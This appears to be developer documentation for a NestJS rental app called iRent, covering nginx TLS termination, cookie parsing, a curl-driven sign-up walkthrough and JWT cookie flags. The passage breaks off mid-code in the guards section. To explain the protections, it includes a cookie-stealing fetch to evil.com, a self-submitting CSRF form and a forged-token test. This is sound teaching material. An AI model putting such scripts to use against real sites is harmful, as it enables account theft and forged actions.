# iRent

This document explains how the project works, one topic at a time. Each section says what a part does, why it is there, and how it works step by step, with examples from our own code.

## Contents

1. [How a request reaches the backend](#1-how-a-request-reaches-the-backend)
2. [Inside the backend: the steps of a request](#2-inside-the-backend-the-steps-of-a-request)
3. [Sign-up, step by step with curl](#3-sign-up-step-by-step-with-curl)
4. [The login cookie and the token](#4-the-login-cookie-and-the-token)
5. [Guards: who may use a route](#5-guards-who-may-use-a-route)
6. [Pipes and DTO validation: is the data OK?](#6-pipes-and-dto-validation-is-the-data-ok)
7. [Foreign keys and `ON DELETE CASCADE`](#7-foreign-keys-and-on-delete-cascade)

---

## 1. How a request reaches the backend

### 1.1 The four stops

When a user clicks "Login", the request does not go straight to the database. It makes four stops:

1. **Browser**: sends the request.
2. **nginx**: receives every request and forwards it to the right service.
3. **Backend** (NestJS): checks the request and runs the logic.
4. **Database** (PostgreSQL): stores the data.

The answer comes back the same way, in reverse.

![Path of a request](diagrams/request-path.svg)

The browser only ever talks to nginx. It never talks to the backend or the database directly.

### 1.2 What the browser sends

For a login, the browser sends:

```
POST https://localhost:8443/api/auth/login
```

In the frontend code we only write the short prefix `/api`, so the request goes to the same address that served the page:

```ts
// frontend/src/config.ts
export const API_URL: string = import.meta.env.VITE_API_URL || '/api';
```

### 1.3 What nginx does

nginx is a program that stands in front of the whole project. It does two jobs: it handles the encryption, and it sends each request to the right service.

1. It receives the encrypted request on port 8443.
2. It decrypts it.
3. It looks at the start of the path to choose where to send it.
4. It forwards the request over the private Docker network.

```nginx
# nginx/nginx.conf
listen 8443 ssl;

location /api/       { proxy_pass http://backend:3000/; }
location /socket.io/ { proxy_pass http://backend:3000; }
location /           { proxy_pass http://frontend:5173; }
```

| Path starts with | Goes to | Used for |
|---|---|---|
| `/api/` | backend | every API call |
| `/socket.io/` | backend | the chat (WebSocket) |
| anything else | frontend | the pages |

nginx removes `/api` before passing the request on. The browser asks for `/api/auth/login`, and the backend receives `/auth/login`.

### 1.4 Why nginx is in front

- **HTTPS.** The subject requires HTTPS for every connection to the backend. Our NestJS app only speaks plain HTTP. nginx holds the certificate and does the encryption for it.
- **One address.** The pages and the API both come from `https://localhost:8443`. Because it is the same site, the browser sends the login cookie with every API call automatically.
- **One door.** Only nginx is reachable from outside. The backend and the database stay hidden behind it.

### 1.5 Who encrypts the request

The browser encrypts it, and nginx decrypts it. For the answer it is the reverse.

Before any data is sent, the browser and nginx do a short setup called the **TLS handshake**:

![TLS handshake](diagrams/tls-handshake.svg)

1. The browser connects to nginx and asks for a secure connection.
2. nginx sends its **certificate**. It contains a public key and says who the server is.
3. nginx signs part of the handshake with its **private key**. The browser checks that signature with the public key. This proves the server really owns the certificate.
4. The browser and nginx agree on one **shared secret key**, known only to the two of them.
5. All the real data is encrypted with that shared key: the password in the login request, the session cookie, every API call.

HTTPS simply means: normal HTTP, sent inside this encrypted connection. Anyone listening on the network sees only unreadable data.

None of this is written in our application code. The browser and nginx do it automatically.

### 1.6 Public key and private key

They are a pair of keys that work together. What one key locks, only the other can unlock.

- **Public key**: given to everyone. It is not a secret.
- **Private key**: kept by the owner. Nobody else ever sees it.

A simple picture: the public key is an open padlock that you hand out to anyone. The private key is the only key that opens it. Anyone can lock a box for you, but only you can open it.

The pair does two jobs:

1. **Secrecy.** A message locked with the public key can only be opened with the private key.
2. **Proof of identity.** A signature made with the private key can be checked by anyone with the public key. If the check passes, the message came from the owner of the private key.

In our HTTPS connection the pair is only used at the start, to prove who the server is and to set up the shared key safely. The shared key then does the actual encryption, because it is much faster.

### 1.7 Our certificate

The certificate and its private key are created when the nginx image is built:

```dockerfile
# nginx/Dockerfile
RUN openssl req -x509 -nodes -newkey rsa:2048 -days 365 \
    -keyout /etc/nginx/ssl/irent.key -out /etc/nginx/ssl/irent.crt -subj "/CN=localhost"
```

- `irent.crt` is the certificate. It is public and sent to every browser.
- `irent.key` is the private key. It exists only inside the nginx container and is never committed to Git.

The certificate is **self-signed**: we created it ourselves, and no trusted authority confirmed it. That is why the browser shows a "not secure" warning on the first visit. The encryption works exactly the same; the browser just cannot verify who we are. This is normal for a project that runs on `localhost`.

### 1.8 Plain HTTP between nginx and the backend

After nginx decrypts the request, it forwards it to the backend over plain HTTP:

```nginx
proxy_pass http://backend:3000/;
```

This does not break the HTTPS rule:

- HTTPS protects data while it crosses a network that other people can listen to. That is the trip between the browser and nginx, and that trip is encrypted.
- The hop from nginx to the backend never leaves the machine. Both run as containers on the same private Docker network, and no outside device can see that traffic.

This setup is called **TLS termination**: the encryption ends at nginx, and nginx forwards the request internally. It is the standard way to do it.

### 1.9 Only one port is open

The rule above only holds if the backend cannot be reached from outside. In `docker-compose.yml`, nginx is the only service that publishes a port:

```yaml
nginx:
  ports:
    - "8443:8443"
```

The backend (3000), the frontend (5173) and the database (5432) publish nothing. They are reachable only from inside the Docker network, by their service names:

| From | To | Address used |
|---|---|---|
| nginx | backend | `http://backend:3000` |
| nginx | frontend | `http://frontend:5173` |
| backend | database | `database:5432` |

Inside a container, `localhost` means the container itself. That is why the backend connects to the database with the name `database`, not `localhost`.

To look at the database without opening its port:

```bash
docker exec -it postgres sh -c 'psql -U "$POSTGRES_USER" -d "$POSTGRES_DB"'
```

---

## 2. Inside the backend: the steps of a request

### 2.1 The steps in order

Once nginx hands a request to the backend, NestJS does not run the controller right away. The request goes through a fixed line of steps:

1. **Middleware**: does general work on the raw request, like reading cookies.
2. **Guards**: decide if the user is allowed to use this route.
3. **Interceptors (before)**: prepare the request, for example by reading uploaded files.
4. **Pipes**: check and convert the input. This is where the **DTO** is checked.
5. **Controller → Service**: the real work.
6. **Interceptors (after)**: can change the answer on its way out.
7. **Response**: sent back to nginx, then to the browser.

![Steps of a request inside NestJS](diagrams/request-lifecycle.svg)

The **exception filter** is not a step in this line. It runs only when one of the steps throws an error. When that happens, the steps after it do not run. For example, if the body does not match the DTO, `ValidationPipe` throws a `400` at step 4, the controller never runs, and the filter sends the answer.

NestJS gives us the line itself: the steps and the order they run in. What runs inside each step is either ready-made or written by us:

| Step | In our project | Ready-made or ours? |
|---|---|---|
| Middleware | `cookieParser`, `RequestMetricsMiddleware` | `cookieParser` is ready-made, the other one is ours |
| Guards | `JwtAuthGuard`, `OptionalJwtAuthGuard` | Ours |
| Interceptors | `FileInterceptor`, `FilesInterceptor` | Ready-made (`@nestjs/platform-express`) |
| Pipes | `ValidationPipe`, `ParseIntPipe` | Ready-made. The DTO classes are ours |
| Controller, Service | `AuthController`, `AuthService`, ... | Ours |
| Exception filter | `ExpectedFailureFilter` | Ours, built on Nest's `BaseExceptionFilter` |

### 2.2 What a middleware is

A middleware is **the first code that touches the request**. It runs before NestJS even picks the controller method that will handle it.

A middleware receives three things:

- `request`: what the client sent.
- `response`: what we will send back.
- `next`: a function that means "I am done, pass the request to the next step".

If a middleware does not call `next()`, the request stops there. It never reaches the guard or the controller.

A middleware does general work that many requests need. It does not know which controller or DTO will be used.

For a request to an `auth` route, two middlewares do the work: `cookieParser` and `RequestMetricsMiddleware`.

### 2.3 `cookieParser`: reading the cookies

`cookieParser` comes ready-made from the `cookie-parser` npm library (version 1.4.7). It is turned on in `backend/src/main.ts`:

```ts
app.use(cookieParser());
```

`app.use(...)` means it runs for **every** request. The parentheses are empty, so we use it with **no secret**. That matters in step 5.

**The problem it solves:** the browser sends all its cookies in one line of text, the `Cookie` header. Node gives us this line as plain text only. To find the token, someone has to cut it into pieces.

![How cookieParser works](diagrams/cookie-parser.svg)

#### Step by step

**Step 1: Already done? Skip.**
```js
if (req.cookies) return next()
```
If something already filled `request.cookies`, it does nothing and moves on. This avoids doing the work twice.

**Step 2: Read the raw cookie text.**
```js
var cookies = req.headers.cookie
```
The browser sends all cookies in one header called `Cookie`. Node gives it as plain text.

**Step 3: Prepare empty boxes.**
```js
req.cookies = {}         // (an empty object)
req.signedCookies = {}
```
Now `request.cookies` always exists, even if it is empty. Later code can safely read it.

**Step 4: No cookies? Stop here.**
```js
if (!cookies) return next()
```
If the `Cookie` header is missing, `request.cookies` stays `{}` and the request moves on.

**Step 5: Cut the text into an object.**
```js
req.cookies = cookie.parse(cookies)
```
It cuts the text at every `;`, then each piece at the first `=`, and removes extra spaces.

Signed cookies are skipped here, because we gave no secret, so `request.signedCookies` stays `{}`.

**Step 6: Call `next()`.**
The request goes to the next step: the metrics middleware, then `JwtAuthGuard`.

#### Example 1: a logged-in user in the browser

The browser sends:
```
Cookie: access_token=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOjd9.xyz; lang=en
```

After `cookieParser`:
```ts
request.cookies = {
  access_token: 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOjd9.xyz',
  lang: 'en'
}
```

Then our guard reads it (`backend/src/auth/jwt-auth.guard.ts`):
```ts
const cookieToken = request.cookies?.access_token;  // → 'eyJhbGci...xyz'
```
The token is found, and the guard checks it.

#### Example 2: curl with no cookie

```bash
curl -X POST http://localhost:3000/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"a@b.com","password":"secret"}'
```

There is no `Cookie` header, so the middleware stops at **step 4**:
```ts
request.cookies = {}
```

That is fine for `/auth/login`, because login does not need a token. On a protected route like `/auth/me`, the guard would find no token and answer `401`.

#### Example 3: curl with a cookie

```bash
curl http://localhost:3000/auth/me \
  -H "Cookie: access_token=eyJhbGci...xyz"
```

This is the same as the browser in example 1. `request.cookies.access_token` is filled, so the guard can check the token.

#### Example 4: a value with special characters

Cookie values cannot contain spaces or some symbols, so browsers encode them:
```
Cookie: name=Oussama%20Ait
```

`cookieParser` decodes them for us:
```ts
request.cookies = { name: 'Oussama Ait' }
```

Our JWT token has no special characters, so this does not affect our auth. It shows that the library does more than a simple split.

#### In one sentence

`cookieParser` turns the `Cookie` text into the `request.cookies` object, so that `JwtAuthGuard` can find `access_token`. It only **reads** the cookie. It never checks whether the token is valid.

### 2.4 `RequestMetricsMiddleware`: timing every request

This middleware is part of the monitoring module (see `docs/README-monitoring.md`). It **times every request and writes down how it ended**: the method, the route, the status and the time it took. It calls `next()` right away, so it never slows down or blocks the request. The numbers appear at `GET /metrics`, where Prometheus reads them and Grafana draws them.

### 2.5 What happens if we remove them

| Removed | Does the app break? | What goes wrong |
|---|---|---|
| `cookieParser` | **Yes**, for logged-in users | The guard cannot read the cookie, so every protected route answers `401` |
| `RequestMetricsMiddleware` | **No** | Only the request numbers in `/metrics` stay empty |

**Without `cookieParser`**, step by step:

1. Login still works. `response.cookie(...)` sets the cookie, and that is an Express feature, not part of `cookieParser`.
2. On the next request, the browser sends the cookie back, but nobody turns it into `request.cookies`. It stays `undefined`.
3. The guard reads the token only from `request.cookies`, so it finds no token.
4. The guard throws `401 "Authentication token is missing"`. The user logged in successfully, but looks logged out right away.

One thing keeps working without it: **the WebSocket chat.** `backend/src/chat/chat.gateway.ts` has its own `getCookie` function that reads the raw cookie text.

---

## 3. Sign-up, step by step with curl

### 3.1 Four requests, one session ID

Creating an account is not one request. It is four, sent one after the other:

![Sign-up in four requests](diagrams/signup-flow.svg)

| Step | Route | What the backend does |
|---|---|---|
| 1 | `POST /auth/register/start` | Checks the name, the birth date (18 or older) and the gender. Saves them in a temporary row of the `registration_session` table, and answers with the ID of that row: the `sessionId`. |
| 2 | `POST /auth/register/contact` | Checks that the email has no account yet. Makes a 6-digit code, saves only its hash, and emails the code. The code lives 5 minutes. |
| 3 | `POST /auth/register/verify` | Compares the code. After 5 wrong tries the code dies. If it is right, the row is marked verified. |
| 4 | `POST /auth/register/finish` | Checks the password rule, hashes the password with bcrypt, creates the user, deletes the temporary row, and sets the login cookie. |

The user exists only after step 4. If someone stops halfway, only the temporary row stays behind. The `user` table is never touched.

The routes are in `backend/src/auth/auth.controller.ts`, and the work is done in `auth.service.ts`.

### 3.2 The curl options we use

| Option | What it does |
|---|---|
| `-s` | Silent: hides the progress bar. |
| `-k` | Accepts our self-signed certificate (see 1.7). Without it, curl stops with a certificate error. |
| `-X POST` | The HTTP method. |
| `-H 'Content-Type: application/json'` | Tells the backend that the body is JSON. |
| `-d '...'` | The body of the request. |
| `-c cookies.txt` | Saves the cookies of the answer in a file. This is the browser **storing** a cookie. |
| `-b cookies.txt` | Sends the cookies from the file with the request. This is the browser **sending a cookie back**. |
| `-w '%{http_code}'` | Prints the real HTTP status after the answer. |

#### Example: forgetting the `Content-Type`

```bash
curl -sk -X POST https://localhost:8443/api/auth/register/start \
  -d '{"firstName":"Test","lastName":"User","dateOfBirth":"1999-05-20","gender":"male"}'
```

```json
{"ok":false,"status":400,"code":"INVALID_REQUEST","message":"firstName must be a string"}
```

Without the header, curl says the body is a form, not JSON. The backend does not find `firstName`, and the DTO check refuses the request.

### 3.3 Step 0: set up

Start the app first (`make`, or `make start` if it is already built). Then paste the blocks below one at a time, **in the same terminal**, so the variables stay. They work in zsh and in bash.

```bash
API=https://localhost:8443/api
rm -f cookies.txt
```

- `API` holds the address, so we don't repeat it in every command.
- `rm -f cookies.txt` starts with no saved cookie, like a new browser.

### 3.4 Step 1: start

```bash
SID=$(curl -sk -X POST $API/auth/register/start \
  -H 'Content-Type: application/json' \
  -d '{"firstName":"Test","lastName":"User","dateOfBirth":"1999-05-20","gender":"male"}' \
  | sed -E 's/.*"sessionId":"([^"]+)".*/\1/')
echo "sessionId: $SID"
```

The backend answers:

```json
{"sessionId":"4b3f7d7e-1f0a-4f7b-9dc0-e7ea3f5850e5","message":"Registration started"}
```

- `|` sends this answer to `sed`.
- `sed` keeps only the UUID.
- `SID=$(...)` stores it in the variable `SID`, so the next steps can send it.

If you see `"ok":false` instead of a UUID, the step failed, and the message says why.

The same thing by hand: run the `curl` alone, copy the `sessionId` from the answer, and paste it into the next commands.

### 3.5 Why the session ID is needed

1. **Sign-up is 4 separate requests.** The name, the email, the code and the password arrive one by one, sometimes minutes apart.
2. **HTTP remembers nothing between requests.** When a code arrives in step 3, the backend has no idea who sent it. Many people can be signing up at the same time.
3. **The session ID links the 4 requests.** Step 1 creates one row and gives back its ID. Every later step sends the ID, so the backend always finds the same row.
4. **It is also a small key.** It is a random UUID and impossible to guess, so nobody else can push a code or a password into your sign-up.

#### Example: two people sign up at the same time

| Time | Request | Session ID sent | What the backend does |
|---|---|---|---|
| 10:00 | Person A, step 1 | none | creates row `aaa…` |
| 10:01 | Person B, step 1 | none | creates row `bbb…` |
| 10:02 | Person A, step 2 | `aaa…` | puts A's email in row `aaa…` |
| 10:03 | Person B, step 2 | `bbb…` | puts B's email in row `bbb…` |
| 10:05 | Person A, step 3, code `482913` | `aaa…` | compares the code with row `aaa…` only |

Without the ID, the backend could not tell whose code `482913` is.

In the frontend, `frontend/src/Pages/SignUpPage.tsx` does the job of `SID`. It keeps the ID after step 1 and sends it with every later step:

```ts
const [sessionId, setSessionId] = useState<string | null>(null)
```

### 3.6 Step 2: the email

This step sends a real email. Use an email you can read and that has no account yet.

```bash
printf 'Email: '; read EMAIL
curl -sk -X POST $API/auth/register/contact \
  -H 'Content-Type: application/json' \
  -d "{\"sessionId\":\"$SID\",\"email\":\"$EMAIL\"}"; echo
```

The backend answers:

```json
{"sessionId":"4b3f7d7e-…","message":"Verification code generated"}
```

- `printf ...; read EMAIL` asks you for the email, so you don't edit the command.
- The body is in **double quotes** this time, so the shell replaces `$SID` and `$EMAIL` with their values. In single quotes (step 1), the shell leaves the text exactly as typed. The `\"` are quotes that belong to the JSON.
- `; echo` adds a line break after the answer. Without it, zsh shows a `%` at the end of the line.

The database keeps only a SHA-256 hash of the code, never the code itself. A new code can be asked for only after 2 minutes.

### 3.7 Step 3: the code

```bash
printf 'Code from the email: '; read CODE
curl -sk -X POST $API/auth/register/verify \
  -H 'Content-Type: application/json' \
  -d "{\"sessionId\":\"$SID\",\"code\":\"$CODE\"}"; echo
```

The backend answers:

```json
{"sessionId":"4b3f7d7e-…","message":"Contact verified successfully"}
```

The code is valid for 5 minutes, and you have 5 tries.

### 3.8 Step 4: the password

This step creates the account and logs you in.

```bash
printf 'Password: '; read PASSWORD
curl -sk -c cookies.txt -X POST $API/auth/register/finish \
  -H 'Content-Type: application/json' \
  -d "{\"sessionId\":\"$SID\",\"password\":\"$PASSWORD\"}"; echo
```

The backend answers:

```json
{"requiresTwoFactor":false,"user":{"id":5,"firstName":"Test","lastName":"User","email":"you@gmail.com",...},"message":"Registration completed successfully"}
```

The password rule: 8 to 64 characters, with a lowercase letter, an uppercase letter, a number and a symbol, for example `Test1234!`. Don't type `"` or `\`: they would break the JSON.

**The token is not in this answer.** It comes in a header of the same answer:

```
Set-Cookie: access_token=eyJhbGci...; Max-Age=604800; Path=/; Expires=Fri, 11 Dec 2026 16:27:06 GMT; HttpOnly; Secure; SameSite=Lax
```

`-c cookies.txt` saved it in a file. Section 4 explains every part of it.

### 3.9 Check that you are logged in, then log out

```bash
curl -sk -b cookies.txt $API/auth/me; echo
```

It shows your new user. `-b cookies.txt` sends the saved cookie, the same way the browser does.

```bash
curl -sk -b cookies.txt -c cookies.txt -X POST $API/auth/logout; echo
curl -sk -b cookies.txt $API/auth/me; echo
```

Logout answers `{"message":"Logged out successfully"}`, with a `Set-Cookie` that deletes the cookie. `-c` writes that change into the file. The second `me` answers an empty body: nobody is logged in.

#### Example: `-c` and `-b` are the browser's two cookie jobs

| The browser | curl |
|---|---|
| stores the cookie it receives in `Set-Cookie` | `-c cookies.txt` |
| sends it back with each request, in the `Cookie` header | `-b cookies.txt` |

Run `me` without `-b`, and it answers empty, as if you had never signed up.

### 3.10 Sign-up with Google (optional)

curl cannot click the Google button, but it can borrow a Google token from the browser:

1. Open DevTools, then the Network tab, and click the Google button on the sign-in page.
2. Open the `google/login` request, and copy the `credential` value from its payload. It is valid for about one hour.

```bash
SID=$(curl -sk -X POST $API/auth/register/start \
  -H 'Content-Type: application/json' \
  -d '{"firstName":"Test","lastName":"User","dateOfBirth":"1999-05-20","gender":"male","credential":"PASTE_TOKEN_HERE"}' \
  | sed -E 's/.*"sessionId":"([^"]+)".*/\1/')
```

The session starts already verified, with the email from Google. Skip steps 2 and 3 and go straight to step 4.

### 3.11 Errors to try

Each line was tested against the running app.

| What you send | Answer |
|---|---|
| Step 1 with `"firstName":"T3st"` | `400` `First and last name must contain only letters` |
| Step 2 with `"email":"not-an-email"` | `400` `email must be an email` |
| Step 2 with an email that already has an account (`hassan.owner@irent.local`) | `409` `This contact is already registered` |
| Step 3 before step 2 | `400` `Request a verification code first` |
| Step 3 with `"code":"12ab"` | `400` `Verification code must be 6 digits` |
| Step 4 before step 3 | `400` `Verify your email first` |
| Step 4 with `"password":"abc"` | `400` `password must be longer than or equal to 8 characters` |
| Step 2 twice within 2 minutes | `429` `Please wait before requesting another code` |
| Step 3 with 5 wrong codes | the 5th says `Too many incorrect attempts. Please request a new code.` |
| Any step with an unknown `sessionId` | a real HTTP `404` `Registration session not found` |

### 3.12 Why errors come back with HTTP 200

Add `-w` to see the real HTTP status:

```bash
curl -sk -X POST $API/auth/register/start \
  -H 'Content-Type: application/json' \
  -d '{"firstName":"T3st","lastName":"User","dateOfBirth":"1999-05-20","gender":"male"}' \
  -w '   <- HTTP %{http_code}\n'
```

```
{"ok":false,"status":400,"code":"INVALID_REQUEST","message":"First and last name must contain only letters"}   <- HTTP 200
```

The answer says `400`, but the HTTP status is `200`. This is on purpose:

1. Chrome prints a red line in the console for every `4xx` answer.
2. The subject forbids errors in the console.
3. A wrong code or a taken email is a normal user mistake, not a bug.

So on the `auth` routes, `ExpectedFailureFilter` (`backend/src/auth/expected-failure.filter.ts`, attached in `auth.controller.ts:53`) turns `400`, `401`, `409` and `429` into HTTP `200` with `"ok":false`. The real status stays in `"status"`, and the frontend reads `ok` and `message`.

A wrong session ID is not a normal user mistake, so it keeps its real `404`:

```
{"message":"Registration session not found","error":"Not Found","statusCode":404}   <- HTTP 404
```

---

## 4. The login cookie and the token

The cookie is created in `backend/src/auth/auth.controller.ts:44`:

```ts
const COOKIE_OPTIONS: CookieOptions = {
  httpOnly: true,
  secure: true,
  sameSite: 'lax',
  path: '/',
};
const COOKIE_MAX_AGE = 7 * 24 * 60 * 60 * 1000;   // 7 days
```

Each setting answers one question:

| Setting | Question it answers | Our value |
|---|---|---|
| `httpOnly` | Can JavaScript in the page read it? | No |
| `secure` | Can it travel over plain HTTP? | No, HTTPS only |
| `path` | Which URLs receive it? | All of them (`/`) |
| `sameSite` | Can another website make the browser send it? | Only through a link (`lax`) |
| `maxAge` | How long does it live? | 7 days |

### 4.1 The cookie file, field by field

After step 4, `cat cookies.txt` shows:

```
# Netscape HTTP Cookie File
# https://curl.se/docs/http-cookies.html
# This file was generated by libcurl! Edit at your own risk.

#HttpOnly_localhost  FALSE  /  TRUE  1797006426  access_token  eyJhbGciOiJIUzI1NiIs...
```

The first lines are comments. The last line is the cookie. Its 7 fields are separated by tabs:

| Field | Value | Meaning |
|---|---|---|
| Domain | `#HttpOnly_localhost` | The cookie belongs to `localhost`. The `#HttpOnly_` prefix is curl's way to mark an **HttpOnly** cookie (see 4.3). It is not a comment. |
| Subdomains | `FALSE` | Sent only to `localhost` itself, not to its subdomains. |
| Path | `/` | Sent with every URL of the site (see 4.4). |
| Secure | `TRUE` | Sent only over HTTPS, never over plain HTTP. |
| Expires | `1797006426` | The end date, in seconds since 1970: 7 days after sign-up. |
| Name | `access_token` | The name the backend looks for. |
| Value | `eyJhbGci...` | The token itself, a JWT (see 4.2). |

The backend also sets `SameSite=Lax`, but this file format has no column for it. curl ignores SameSite, because it is not a browser and never visits other websites.

#### Example: read the expiry date

```bash
date -u -d @1797006426
```

```
Fri Dec 11 04:27:06 PM UTC 2026
```

### 4.2 The token: a JWT

The value of the cookie is a **JWT** (JSON Web Token): three parts separated by dots.

![The parts of the JWT and the checks of the guard](diagrams/jwt-token.svg)

1. **Header**: how the token is signed. It decodes to `{"alg":"HS256","typ":"JWT"}`.
2. **Payload**: the data. It decodes to `{"sub":5,"sessionVersion":0,"iat":1796401626,"exp":1797006426}`.
3. **Signature**: made from the header, the payload and the server's secret key (`JWT_SECRET` in `.env`), with HMAC-SHA256.

| Payload key | Meaning |
|---|---|
| `sub` | "Subject": the user ID, here 5. |
| `sessionVersion` | Goes up by one when the password is changed or reset. Every older token then stops working. |
| `iat` | "Issued at": when the token was made. |
| `exp` | "Expires": 7 days later (`expiresIn: '7d'` in `backend/src/auth/jwt.module.ts`). |

The header and the payload are only **encoded**, not encrypted. Anyone who has the token can read them. Only the signature is protected.

#### Example 1: read the payload yourself

```bash
grep access_token cookies.txt | cut -f7 | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; echo
```

```json
{"sub":5,"sessionVersion":0,"iat":1796401626,"exp":1797006426}
```

1. `grep` keeps the cookie line.
2. `cut -f7` keeps the 7th field: the token.
3. `cut -d. -f2` keeps the part between the two dots: the payload.
4. `tr` and `base64 -d` decode it. `2>/dev/null` hides a warning about the missing `=` at the end.

#### How the guard checks the token

On every protected request, `JwtAuthGuard` (`backend/src/auth/jwt-auth.guard.ts`) does three checks:

```ts
const payload = await this.jwtService.verifyAsync<JwtPayload>(token);   // 1. signature and expiry
const user = await this.dataSource.getRepository(User).findOne({        // 2. the user exists
  where: { id: payload.sub },
  select: { id: true, sessionVersion: true },
});
if (!user || (payload.sessionVersion ?? 0) !== user.sessionVersion) {   // 3. same session version
  throw new Error('Session is no longer valid');
}
```

If one check fails, the answer is `401 "Invalid or expired token"`. If there is no token at all, it is `401 "Authentication token is missing"`.

#### Example 2: change the user ID inside the token

Try to become user 1 by changing `sub` in the payload, and keep the old signature:

```bash
T=$(grep access_token cookies.txt | cut -f7)
H=$(echo $T | cut -d. -f1)
S=$(echo $T | cut -d. -f3)
P=$(printf '{"sub":1,"sessionVersion":0,"iat":1796401626,"exp":1797006426}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -sk -H "Cookie: access_token=$H.$P.$S" $API/auth/security; echo
```

```json
{"ok":false,"status":401,"code":"UNAUTHORIZED","message":"Invalid or expired token"}
```

The signature was made for the old payload. Making a new one needs `JWT_SECRET`, which only the server has. So check 1 fails.

#### Example 3: logout does not kill the token

```bash
T=$(grep access_token cookies.txt | cut -f7)                # copy the token first
curl -sk -b cookies.txt -c cookies.txt -X POST $API/auth/logout; echo
curl -sk -H "Cookie: access_token=$T" $API/auth/me; echo     # still shows your user
```

Logout only asks the browser to delete its copy of the cookie (`clearCookie`). The token itself stays valid until `exp`. To make every copy stop working right away, change the password: `sessionVersion` goes up, and check 3 fails.

### 4.3 HttpOnly: JavaScript cannot read the cookie

![HttpOnly and Path](diagrams/cookie-httponly-path.svg)

**What it means.** The browser still sends the cookie with every request, but JavaScript in the page cannot see it. `document.cookie` does not list it.

**Why.** It protects against **XSS**: an attacker who manages to run their own script in our page. React already shows user text as plain text, never as HTML, so this is hard to do. HttpOnly is a second wall, in case a bug ever lets a script in.

#### Example: a script that tries to steal the token

```js
fetch('https://evil.com/steal?c=' + document.cookie)
```

- **Without HttpOnly**, `document.cookie` contains `access_token=eyJ...`. The attacker receives the token and can use the account from their own computer for 7 days.
- **With HttpOnly**, the token is not in `document.cookie`. There is nothing to steal.

**In our project.** The frontend never reads the cookie; there is no `document.cookie` in `frontend/src`. It only asks the browser to attach it:

- `fetch` calls use `credentials: 'include'`.
- The chat connects with `io(wsUrl, { withCredentials: true })` in `frontend/src/context/ChatContext.tsx`.

This is also why `GET /auth/me` exists. The page cannot read the token, so it asks the backend "who am I?".

**Try it.** Log in, then type `document.cookie` in the DevTools console: `access_token` is not there. In the Application tab, under Cookies, you see it with a check in the HttpOnly column. DevTools is not page JavaScript, so it can see it.

**Limit.** HttpOnly stops the token from being stolen. A script already running in the page can still send requests in the user's name while the page is open. HttpOnly is one layer of protection, not a full fix for XSS.

### 4.4 Path: which URLs receive the cookie

**What it means.** The browser sends the cookie only to URLs that start with this path. `/` means every URL of the site.

**In our project.** Two parts need the cookie:

- the API, read by the guard in `backend/src/auth/jwt-auth.guard.ts:62`;
- the chat, read in `backend/src/chat/chat.gateway.ts:63`. It lives at `/socket.io/`, outside `/api`.

Only `/` covers both.

#### Example: a wrong value

Suppose the path were `/api/auth`:

| Request | Cookie sent? | Result |
|---|---|---|
| `/api/auth/me` | yes | works |
| `/api/listings` | no | the backend sees nobody logged in |
| `/socket.io/` (chat) | no | the chat refuses the connection |

**Detail for the defense.** The browser knows a cookie by its name, its domain and its path. To delete it, logout must give the same path. That is why `auth.controller.ts:132` passes the same options that created it:

```ts
response.clearCookie('access_token', COOKIE_OPTIONS);
```

With a different path, logout would fail silently, and the user would stay logged in.

Path decides where the cookie goes. It is not a security barrier.

### 4.5 SameSite=Lax: other websites cannot use the cookie

**What it means.** It decides whether the browser sends the cookie when the request **starts on another website**. Our own pages and our API share one address (see 1.4), so our own requests always carry it.

![SameSite=Lax](diagrams/samesite-lax.svg)

**The attack it stops: CSRF** (Cross-Site Request Forgery). Another website makes your browser send a request to iRent, hoping your cookie goes with it.

#### Example: a hidden form on another site

You are logged in to iRent. Then you open `evil.com`, which contains:

```html
<form method="POST" action="https://localhost:8443/api/users/7/reviews">
  <input name="rating" value="1">
  <input name="comment" value="Terrible host">
</form>
<script>document.forms[0].submit()</script>
```

The form sends itself as soon as the page opens.

- **Without SameSite protection**, the browser attaches your cookie. The backend thinks *you* wrote this 1-star review.
- **With `Lax`**, the request comes from another site and is a `POST`, so the browser does not attach the cookie. The guard sees nobody and answers `401`. No review is posted. The guard runs before the DTO check (see 2.1), so the request never gets further.

#### The three values

| Value | Cookie sent when the request starts on another site | Effect |
|---|---|---|
| `Strict` | never | You click an iRent link in Gmail and arrive logged out. Safe, but annoying. |
| `Lax` (ours) | only when you open a page through a link (a `GET`) | The link from Gmail works, and you arrive logged in. A hidden form, a `fetch` or an iframe from `evil.com` gets no cookie. |
| `None` | always (allowed only with `Secure`) | Needed only when other websites must use our login. Not our case. |

**The rule `Lax` depends on.** A `GET` request must never change data, because `Lax` still sends the cookie with `GET` page visits. Our app follows this rule: logout, delete, password change and 2FA all use `POST`, `PATCH` or `DELETE`.

**Try it.** In DevTools, Application tab, under Cookies, the SameSite column shows `Lax`.

### 4.6 In one sentence

The session ID links the four sign-up requests to one temporary row. The JWT in the cookie says who you are, and its signature stops anyone from changing it. HttpOnly keeps it away from scripts, Secure keeps it on HTTPS, Path sends it to both the API and the chat, and SameSite=Lax stops other websites from using it, while links from an email still open the site logged in.

---

## 5. Guards: who may use a route

### 5.1 Before the guard: who gives the cookie

The guard only **checks** the cookie. It never creates it. The cookie is given by the **backend**, in the `auth` module, at the end of a successful login. Four parts play a role:

![Who gives the cookie](diagrams/cookie-giver.svg)

| Part | File | Its job |
|---|---|---|
| Frontend | `frontend/src/Pages/LoginPage.tsx`, `frontend/src/services/api.ts` | Sends the email and the password. It never touches the cookie. |
| `AuthService` | `backend/src/auth/auth.service.ts` | Checks the password, then **makes the token**. |
| `AuthController` | `backend/src/auth/auth.controller.ts` | **Puts the token in a cookie.** |
| Browser | | **Keeps the cookie**, and sends it back with every request. |

nginx sits in the middle, but it does not change the cookie.

Step by step, for a login:

1. The frontend calls `api('/auth/login', 'POST', { email, password })`. `api.ts` sends it with `credentials: 'include'`.
2. nginx passes the request to `AuthController`, which calls `authService.validateCredentials(data)`.
3. `AuthService` checks the password with bcrypt. If it is right, it makes the token:
   ```ts
   // auth.service.ts: issueAuthenticatedSession()
   const accessToken = await this.jwtService.signAsync({
     sub: user.id,
     sessionVersion: user.sessionVersion || 0,
   });
   ```
4. It returns `{ requiresTwoFactor: false, accessToken, user }` to the controller.
5. `AuthController` moves the token from the answer into a cookie:
   ```ts
   // auth.controller.ts: startSession()
   const { accessToken, ...body } = result;
   response.cookie('access_token', accessToken, {
     ...COOKIE_OPTIONS,
